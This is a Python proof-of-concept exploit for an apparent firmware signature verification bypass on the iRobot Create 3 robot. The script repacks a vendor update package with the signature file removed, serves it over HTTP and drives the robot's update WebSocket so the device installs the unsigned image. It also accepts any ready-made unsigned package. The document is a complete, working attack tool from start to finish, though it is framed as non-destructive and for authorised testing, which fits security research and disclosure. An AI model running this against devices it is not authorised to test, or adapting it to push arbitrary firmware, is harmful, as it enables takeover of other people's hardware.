#!/usr/bin/env python3
"""
Non-destructive PoC for the iRobot Create 3 firmware signature verification bypass.

The script does two things:
  1. builds an .swu package from a vendor release image by removing ONLY the
     "sw-description.sig" entry (proof that authenticity verification is skipped
     when the signature file is absent);
  2. serves it over HTTP and drives the robot's update WebSocket so the robot
     downloads and installs it.

The firmware is downloaded to /data/latest_ota.swu and the stock installer is invoked. Only run this against a
device you are authorised to test, and expect the robot to reboot into the
supplied image.

Usage:
    python3 poc.py --robot 192.168.10.1 \
                   --vendor-swu Create3-H.1.1.swu \
                   --listen <your-ip> --port 8000

If you already have your own .swu, pass --swu <file> instead of --vendor-swu.
"""

import argparse
import base64
import http.server
import os
import shutil
import socket
import socketserver
import struct
import subprocess
import sys
import tempfile
import threading
import time

ENTRIES_FIRST = "sw-description"


# --------------------------------------------------------------------------
# package construction
# --------------------------------------------------------------------------
def build_unsigned_swu(vendor_swu, out_path):
    """Repack vendor_swu with sw-description.sig removed (cpio, crc format)."""
    work = tempfile.mkdtemp(prefix="c3swu-")
    try:
        with open(vendor_swu, "rb") as fh:
            subprocess.run(["cpio", "-idm", "--quiet"], cwd=work,
                           stdin=fh, check=True)
        sig = os.path.join(work, "sw-description.sig")
        if os.path.exists(sig):
            os.remove(sig)
        # sw-description must be the first archive member
        members = [ENTRIES_FIRST]
        for name in ("swupdate-install.sh", "fitImage",
                     "base-image-sundial.squashfs-xz"):
            if os.path.exists(os.path.join(work, name)):
                members.append(name)
        other = sorted(set(os.listdir(work)) - set(members) - {"sw-description.sig"})
        members += other
        listing = "\n".join(members) + "\n"
        with open(out_path, "wb") as out:
            subprocess.run(["cpio", "-o", "-H", "crc", "--quiet"],
                           cwd=work, input=listing.encode(), stdout=out, check=True)
        return out_path
    finally:
        shutil.rmtree(work, ignore_errors=True)


def assert_unsigned(swu_path):
    out = subprocess.run(["cpio", "-it", "--quiet", "-F", swu_path],
                         capture_output=True, check=True).stdout.decode()
    assert "sw-description.sig" not in out, "package still contains a signature"
    assert ENTRIES_FIRST in out, "package does not contain sw-description"


# --------------------------------------------------------------------------
# HTTP server that hosts the package
# --------------------------------------------------------------------------
class Handler(http.server.SimpleHTTPRequestHandler):
    def log_message(self, fmt, *args):
        sys.stderr.write("[http] " + (fmt % args) + "\n")


def serve(directory, bind, port):
    class Server(socketserver.TCPServer):
        allow_reuse_address = True

    handler = lambda *a, **kw: Handler(*a, directory=directory, **kw)  # noqa: E731
    httpd = Server((bind, port), handler)
    t = threading.Thread(target=httpd.serve_forever, daemon=True)
    t.start()
    return httpd


# --------------------------------------------------------------------------
# minimal WebSocket client (text frames, client masking)
# --------------------------------------------------------------------------
def ws_handshake(sock, host, path, protocol):
    key = base64.b64encode(os.urandom(16)).decode()
    req = ("GET %s HTTP/1.1\r\n"
           "Host: %s\r\n"
           "Upgrade: websocket\r\n"
           "Connection: Upgrade\r\n"
           "Sec-WebSocket-Key: %s\r\n"
           "Sec-WebSocket-Version: 13\r\n"
           "Sec-WebSocket-Protocol: %s\r\n\r\n"
           % (path, host, key, protocol))
    sock.sendall(req.encode())
    resp = b""
    while b"\r\n\r\n" not in resp:
        chunk = sock.recv(4096)
        if not chunk:
            break
        resp += chunk
    head, _, rest = resp.partition(b"\r\n\r\n")
    return head.decode(errors="replace"), rest


def ws_send_text(sock, text):
    payload = text.encode()
    mask = os.urandom(4)
    n = len(payload)
    if n < 126:
        hdr = bytes([0x81, 0x80 | n])
    elif n < 65536:
        hdr = bytes([0x81, 0x80 | 126]) + struct.pack(">H", n)
    else:
        hdr = bytes([0x81, 0x80 | 127]) + struct.pack(">Q", n)
    masked = bytes(c ^ mask[i % 4] for i, c in enumerate(payload))
    sock.sendall(hdr + mask + masked)


def ws_recv_text(sock, buf):
    while True:
        if len(buf) >= 2:
            b0, b1 = buf[0], buf[1]
            ln, off = b1 & 0x7F, 2
            if ln == 126 and len(buf) >= 4:
                ln, off = struct.unpack(">H", buf[2:4])[0], 4
            elif ln == 127 and len(buf) >= 10:
                ln, off = struct.unpack(">Q", buf[2:10])[0], 10
            if len(buf) >= off + ln and not (ln == 126 and len(buf) < 4):
                return b0 & 0x0F, buf[off:off + ln], buf[off + ln:]
        chunk = sock.recv(8192)
        if not chunk:
            return None, b"", buf
        buf += chunk


def drive_update(robot, url, timeout=180):
    sock = socket.create_connection((robot, 80), timeout=20)
    sock.settimeout(20)
    head, rest = ws_handshake(sock, robot, "/firmware-update-ws", "dynamic")
    status = head.splitlines()[0] if head else ""
    print("[ws] " + status)
    if "101" not in status:
        print(head)
        return 1
    print("[ws] sending url: " + url)
    ws_send_text(sock, url)
    buf = rest
    deadline = time.time() + timeout
    while time.time() < deadline:
        try:
            op, payload, buf = ws_recv_text(sock, buf)
        except socket.timeout:
            print("[ws] timeout")
            break
        if op is None:
            print("[ws] closed by peer")
            break
        if op == 0x8:
            print("[ws] close frame")
            break
        print("[ws] " + payload.decode(errors="replace"))
    sock.close()
    return 0


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--robot", required=True, help="robot address, e.g. 192.168.10.1")
    src = ap.add_mutually_exclusive_group(required=True)
    src.add_argument("--vendor-swu", help="vendor release .swu to strip the signature from")
    src.add_argument("--swu", help="ready-made unsigned .swu")
    ap.add_argument("--listen", default="0.0.0.0", help="address the HTTP server binds to")
    ap.add_argument("--advertise", help="address the robot should use (defaults to --listen)")
    ap.add_argument("--port", type=int, default=8000)
    ap.add_argument("--build-only", action="store_true")
    args = ap.parse_args()

    workdir = tempfile.mkdtemp(prefix="c3poc-")
    if args.swu:
        swu = os.path.abspath(args.swu)
    else:
        swu = os.path.join(workdir, "unsigned.swu")
        print("[*] rebuilding %s without sw-description.sig" % args.vendor_swu)
        build_unsigned_swu(args.vendor_swu, swu)
    assert_unsigned(swu)
    print("[*] unsigned package ready: %s (%d bytes)" % (swu, os.path.getsize(swu)))
    if args.build_only:
        print("[*] --build-only, exiting")
        return 0

    advertise = args.advertise or args.listen
    if advertise in ("0.0.0.0", "::"):
        sys.exit("use --advertise <ip> so the robot can reach the HTTP server")

    serve(os.path.dirname(swu), args.listen, args.port)
    url = "http://%s:%d/%s" % (advertise, args.port, os.path.basename(swu))
    print("[*] serving %s" % url)
    time.sleep(0.5)
    return drive_update(args.robot, url)


if __name__ == "__main__":
    sys.exit(main())
